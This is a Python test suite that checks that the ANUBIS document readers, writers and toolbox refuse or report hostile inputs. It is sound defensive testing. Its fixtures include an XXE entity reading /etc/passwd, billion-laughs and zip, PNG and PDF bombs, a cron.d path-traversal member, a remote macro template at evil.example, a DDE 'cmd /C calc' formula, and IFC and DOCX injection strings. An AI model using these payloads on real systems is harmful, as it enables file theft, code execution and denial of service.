"""Adversarial inputs for the ANUBIS readers, writers and tools. Every hostile file must be refused or reported,
never crash the tool, hang, exhaust memory, write outside its path or smuggle active content into a deliverable."""
import base64
import io
import json
import os
import re
import struct
import time
import unittest
import zipfile
import zlib

from anubis import docxw, drawings, dxfw, formula as fx, ifc, mcpx, ooxml, package, pdf, raster
from fakes import FakeSession
from horus_evidence import Evidence
from horus_tools import ToolBox
from ptah import deliverables

BILLION_LAUGHS = (b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">'
                  b'<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;">]><x>&lol3;</x>')
XXE = b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'


def zip_of(members: dict, compress=zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compress) as z:
        for n, d in members.items():
            z.writestr(n, d)
    return buf.getvalue()


def bomb() -> bytes:
    return zip_of({"[Content_Types].xml": "<Types/>", "word/document.xml": b"\0" * (60 << 20)})


class TestZipAndXml(unittest.TestCase):
    def test_zip_bomb_is_not_expanded(self):
        data = bomb()
        self.assertLess(len(data), 200_000)
        with self.assertRaises(ooxml.OoxmlError):
            ooxml.read_docx(data)
        self.assertNotEqual(deliverables.binary_integrity("b.docx", len(data), data)["status"], "PASS")

    def test_entity_expansion_and_xxe_refused_everywhere(self):
        for payload in (BILLION_LAUGHS, XXE):
            with self.assertRaises(ooxml.OoxmlError):
                ooxml.read_docx(zip_of({"word/document.xml": payload}))
            with self.assertRaises(ooxml.OoxmlError):
                ooxml.read_xlsx(zip_of({"xl/workbook.xml": payload}))
            with self.assertRaises(ValueError):
                drawings.read_svg(payload.replace(b"<x>", b"<svg>").replace(b"</x>", b"</svg>"))

    def test_traversal_members_fail_the_package_check(self):
        data = zip_of({"../../etc/cron.d/x": "boom", "ok.txt": "fine"})
        self.assertEqual(package.check_zip(data)["status"], "FAIL")
        for name in ("/abs", "C:\\win", "..\\up"):
            with self.assertRaises(ValueError):
                package.build_zip({name: "x"})

    def test_docx_external_links_and_macros_reported(self):
        rels = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="r9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
                'attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
        doc = ('<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/'
               'main"><w:body><w:p><w:r><w:t>hi</w:t></w:r></w:p></w:body></w:document>')
        out = ooxml.read_docx(zip_of({"word/document.xml": doc, "word/_rels/document.xml.rels": rels,
                                      "word/vbaProject.bin": b"\0"}))
        self.assertEqual(out["external_links"], ["http://evil.example/t.dotm"])
        self.assertEqual(out["macros"], ["word/vbaProject.bin"])


class TestFormulas(unittest.TestCase):
    def test_dde_and_external_functions_are_never_written(self):
        for f in ("=cmd|' /C calc'!A0", "=WEBSERVICE(\"http://x\")", "=HYPERLINK(\"http://x\",\"a\")",
                  "=CALL(\"kernel32\",\"x\")", "=1+IMPORTXML(\"u\",\"//a\")"):
            with self.assertRaises(ooxml.OoxmlError):
                ooxml.write_xlsx({"S": [[f]]})
        data, _ = ooxml.write_xlsx({"S": [["'=cmd|' /C calc'!A0", "=\"a|b\""]]})  # literal text; '|' in a string
        cells = ooxml.read_xlsx(data)["sheets"][0]["rows"][0]["cells"]
        self.assertEqual(cells["A1"], "=cmd|' /C calc'!A0")
        self.assertEqual(cells["B1"], {"v": "a|b", "f": "=\"a|b\""})

    def test_risky_formulas_in_a_read_workbook_are_flagged(self):
        data, _ = ooxml.write_xlsx({"S": [[1, "=A1*2"]]})
        z = zipfile.ZipFile(io.BytesIO(data))
        parts = {n: z.read(n) for n in z.namelist()}
        parts["xl/worksheets/sheet1.xml"] = parts["xl/worksheets/sheet1.xml"].replace(
            b"<f>A1*2</f>", b"<f>WEBSERVICE(&quot;http://x&quot;)</f>")
        audit = ooxml.read_xlsx(zip_of(parts))["formula_audit"]
        self.assertEqual(audit["risky"][0]["cell"], "S!B1")

    def test_depth_length_and_cycles_are_bounded(self):
        with self.assertRaises(fx.FormulaError):
            fx.evaluate("=" + "(" * 500 + "1" + ")" * 500, lambda s, r: None)
        with self.assertRaises(fx.FormulaError):
            fx.evaluate("=" + "1+" * 5000 + "1", lambda s, r: None)
        _, rep = ooxml.write_xlsx({"S": [["=B1", "=A1"]]})
        self.assertEqual(sorted(rep["uncached"]), ["S!A1", "S!B1"])
        up = [[f"=A{r + 1}+1"] for r in range(1, 3000)] + [[1]]  # upward chain 3000 deep
        _, rep = ooxml.write_xlsx({"S": up})
        self.assertTrue(rep["uncached"])  # refused, not a crash

    def test_long_downward_running_total_is_fine(self):
        rows = [[1, 1]] + [[1, f"=B{r - 1}+A{r}"] for r in range(2, 1001)]
        data, rep = ooxml.write_xlsx({"S": rows})
        self.assertEqual(rep["uncached"], [])
        self.assertEqual(ooxml.read_xlsx(data, max_rows=0)["formula_audit"]["mismatch"], [])


class TestDrawingsAndRaster(unittest.TestCase):
    def test_png_pixel_bomb_and_inflate_bomb(self):
        def png(w, h, idat):
            def ch(k, b):
                return struct.pack(">I", len(b)) + k + b + struct.pack(">I", zlib.crc32(k + b) & 0xFFFFFFFF)
            return b"\x89PNG\r\n\x1a\n" + ch(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 0, 0, 0, 0)) + ch(
                b"IDAT", idat) + ch(b"IEND", b"")
        with self.assertRaises(raster.RasterError):
            raster.decode_png(png(20000, 20000, zlib.compress(b"\0" * 10)))
        t = time.time()
        with self.assertRaises(raster.RasterError):  # header says 10x10, data inflates to 50 MB
            raster.decode_png(png(10, 10, zlib.compress(b"\0" * (50 << 20))))
        self.assertLess(time.time() - t, 5)
        with self.assertRaises(raster.RasterError):
            raster.decode_png(b"\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR")

    def test_dxf_garbage_and_entity_cap(self):
        out = drawings.read_dxf(b"0\nSECTION\n2\nENTITIES\n0\nLINE\n10\nnot-a-number\n20\n1e999\n0\nENDSEC\n0\nEOF\n")
        self.assertEqual(out["entities"], {"LINE": 1})
        with self.assertRaises(ValueError):
            drawings.read_dxf(b"\x00\x01binary")
        with self.assertRaises(dxfw.DxfError):
            dxfw.write_dxf({"entities": [{"type": "line", "start": [0, 0], "end": [1, 1]}] * 200_001})

    def test_pdf_flate_bomb_and_lying_length(self):
        big = zlib.compress(b"BT (x) Tj ET " + b" " * (60 << 20))
        data = (b"%PDF-1.4\n1 0 obj << /Filter /FlateDecode /Length " + str(len(big)).encode() + b" >>\nstream\n" + big
                + b"\nendstream\nendobj\n%%EOF\n")
        t = time.time()
        out = pdf._fallback(data, 1000)  # pylint: disable=protected-access
        self.assertLess(time.time() - t, 10)
        self.assertLessEqual(len(out["text"]), 1000)
        lying = b"%PDF-1.4\n1 0 obj << /Length 999999999 >>\nstream\nBT (y) Tj ET\nendstream\nendobj\n%%EOF\n"
        pdf._fallback(lying, 1000)  # pylint: disable=protected-access


class TestIfcAndDocx(unittest.TestCase):
    def test_hostile_names_are_escaped(self):
        name = "W');#1=IFCPROJECT('x',$,$,$,$,$,$,$,$);/* \\ Ñ 中"
        data, rep = ifc.build_ifc({"project": name, "storeys": [{"name": name, "elements": [
            {"kind": "wall", "name": name, "length": 1, "width": 0.2, "height": 3}]}]})
        self.assertEqual(rep["status"], "PASS", rep["findings"])
        self.assertEqual(len(re.findall(r"^#\d+=IFCPROJECT\(", data.decode("ascii"), re.M)), 1)
        self.assertIn("W\u0027\u0027);#1=IFCPROJECT", data.decode("ascii"))  # the quote is doubled inside the string

    def test_validator_on_hostile_files(self):
        self.assertEqual(ifc.validate_ifc(b"ISO-10303-21;\nDATA;\n#1=IFCWALL('x'" + b",#9" * 50000 + b");\n")["status"],
                         "FAIL")
        dup = ifc.build_ifc({"storeys": [{"elements": [{"kind": "wall", "length": 1, "width": 1, "height": 1}]}]})[0]
        text = dup.decode()
        gid = text.split("IFCWALL('")[1][:22]
        text = text.replace("IFCSITE('", f"IFCSITE('{gid}", 1)
        text = text.replace(f"IFCSITE('{gid}" + text.split(f"IFCSITE('{gid}")[1][:22], f"IFCSITE('{gid}", 1)
        self.assertEqual(ifc.validate_ifc(text.encode())["status"], "FAIL")

    def test_docx_xml_injection_is_escaped(self):
        data, _ = docxw.write_docx({"blocks": [{"type": "paragraph",
                                                "text": "</w:t></w:r><w:r><w:t>injected<!DOCTYPE x>&amp;"}]})
        back = ooxml.read_docx(data)
        self.assertIn("</w:t></w:r><w:r><w:t>injected<!DOCTYPE x>&amp;", back["text"])
        self.assertEqual(back["paragraphs"], 1)


class TestToolBoxHostile(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        os.environ["HORUS_ANUBIS"] = "1"
        self.session = FakeSession(files={"/app/bomb.docx": bomb(), "/app/x.svg": BILLION_LAUGHS,
                                          "/app/evil.zip": zip_of({"../x": "1"}), "/app/rand.bin": os.urandom(4096)})
        self.box = ToolBox(self.session, Evidence(), writable=True)

    async def asyncTearDown(self):
        os.environ.pop("HORUS_ANUBIS", None)

    async def test_hostile_files_give_errors_not_crashes(self):
        for path in ("bomb.docx", "x.svg", "rand.bin"):
            out, _ = await self.box.run("inspect_file", {"path": path})
            self.assertTrue(out.startswith(("error:", "{")), out[:200])
        out, _ = await self.box.run("check_deliverable", {"path": "evil.zip"})
        self.assertEqual(json.loads(out)["package"]["status"], "FAIL")

    async def test_package_members_cannot_escape(self):
        self.session.fs["/etc/secret"] = b"s"
        out, _ = await self.box.run("package_zip", {"path": "out.zip", "files": ["/etc/secret"]})
        names = zipfile.ZipFile(io.BytesIO(self.session.fs["/app/out.zip"])).namelist()
        self.assertEqual(sorted(names), ["MANIFEST.json", "secret"])
        self.assertIn('"PASS"', out)

    async def test_mcp_oversized_blob_not_saved(self):
        res = {"content": [{"type": "image", "mimeType": "image/png",
                            "data": base64.b64encode(b"\0" * (mcpx.MAX_BLOB + 1)).decode()}]}
        out = await mcpx.save_blobs(self.session, res, [0])
        self.assertIn("not saved", out["content"][0]["text"])
        self.assertFalse(any(p.startswith("/tmp/horus_mcp/") for p in self.session.fs))


if __name__ == "__main__":
    unittest.main()
